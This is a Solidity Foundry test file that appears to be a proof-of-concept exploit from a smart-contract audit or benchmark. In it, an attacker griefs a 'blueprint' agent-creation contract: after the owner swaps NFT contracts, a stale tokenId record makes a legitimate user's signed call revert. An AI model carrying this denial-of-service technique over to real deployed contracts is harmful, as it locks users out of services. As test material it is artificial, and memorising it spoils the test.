// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L02_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 oldNFT = new MockERC721();
        MockERC721 newNFT = new MockERC721();
        address alice = address(0xA11CE);
        uint256 bobPk = 0xB0B;
        address bob = vm.addr(bobPk);

        oldNFT.mint(alice, 4);
        oldNFT.mint(bob, 5);
        newNFT.mint(bob, 4);

        blueprint.setNFTContractAddress(address(oldNFT));

        // First probe: Bob legitimately creates an agent with tokenId 5 on the old NFT contract
        bytes memory data1 = _buildData(bytes32(uint256(2)), "proposal2", "server2", 5, bobPk);
        vm.startPrank(bob);
        bool okBefore = _probe("bob_create_agent", address(blueprint), data1);
        vm.stopPrank();
        assertTrue(okBefore, "first probe should succeed");

        // Alice (registered as attacker for impact attribution) marks tokenId 4 as Pickup on old contract
        _attacker(alice);
        vm.prank(alice);
        blueprint.createAgentWithNFT(bytes32(uint256(1)), "proposal1", address(0), "server1", 4);

        // Owner switches the payment NFT contract to the new one
        blueprint.setNFTContractAddress(address(newNFT));

        // Second probe: Bob tries to create an agent with tokenId 4 on the new NFT contract
        bytes memory data2 = _buildData(bytes32(uint256(3)), "proposal3", "server3", 4, bobPk);
        vm.startPrank(bob);
        bool okAfter = _probe("bob_create_agent", address(blueprint), data2);
        vm.stopPrank();
        assertFalse(okAfter, "second probe should revert due to tokenId collision");
    }

    function _buildData(
        bytes32 projectId,
        string memory base64Proposal,
        string memory serverURL,
        uint256 tokenId,
        uint256 pk
    ) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        return abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            projectId,
            base64Proposal,
            address(0),
            serverURL,
            sig,
            tokenId
        );
    }
}
